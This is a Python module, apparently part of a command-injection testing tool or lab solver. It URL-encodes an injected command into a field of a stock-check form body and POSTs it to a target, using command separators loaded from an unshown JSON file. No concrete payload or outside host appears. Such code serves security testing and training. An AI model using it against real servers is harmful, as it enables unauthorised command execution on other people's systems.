from __future__ import annotations

import json
import re
from pathlib import Path
from urllib.parse import quote

import httpx

from ..client import Target

BODY = "productId=1&storeId=1"
_DATA = Path(__file__).parent / "data"


def load(name: str) -> list[str]:
    return json.loads((_DATA / f"{name}.json").read_text())


SEPARATORS = load("separators")


def set_field(form: str, field: str, value: str) -> str:
    enc = quote(value, safe="%")
    return re.sub(rf"({re.escape(field)}=)[^&]*", lambda m: m.group(1) + enc, form, count=1)


def inject(base: str, template: str, cmd: str) -> str:
    return base + template.format(cmd=cmd)


def send(url: str, path: str, param: str, value: str, *, body: str = BODY, session: str | None = None) -> httpx.Response:
    form = set_field(body, param, value)
    with Target.from_url(url, session=session, http2=False) as t:
        return t.post(path, content=form, headers={"Content-Type": "application/x-www-form-urlencoded"})
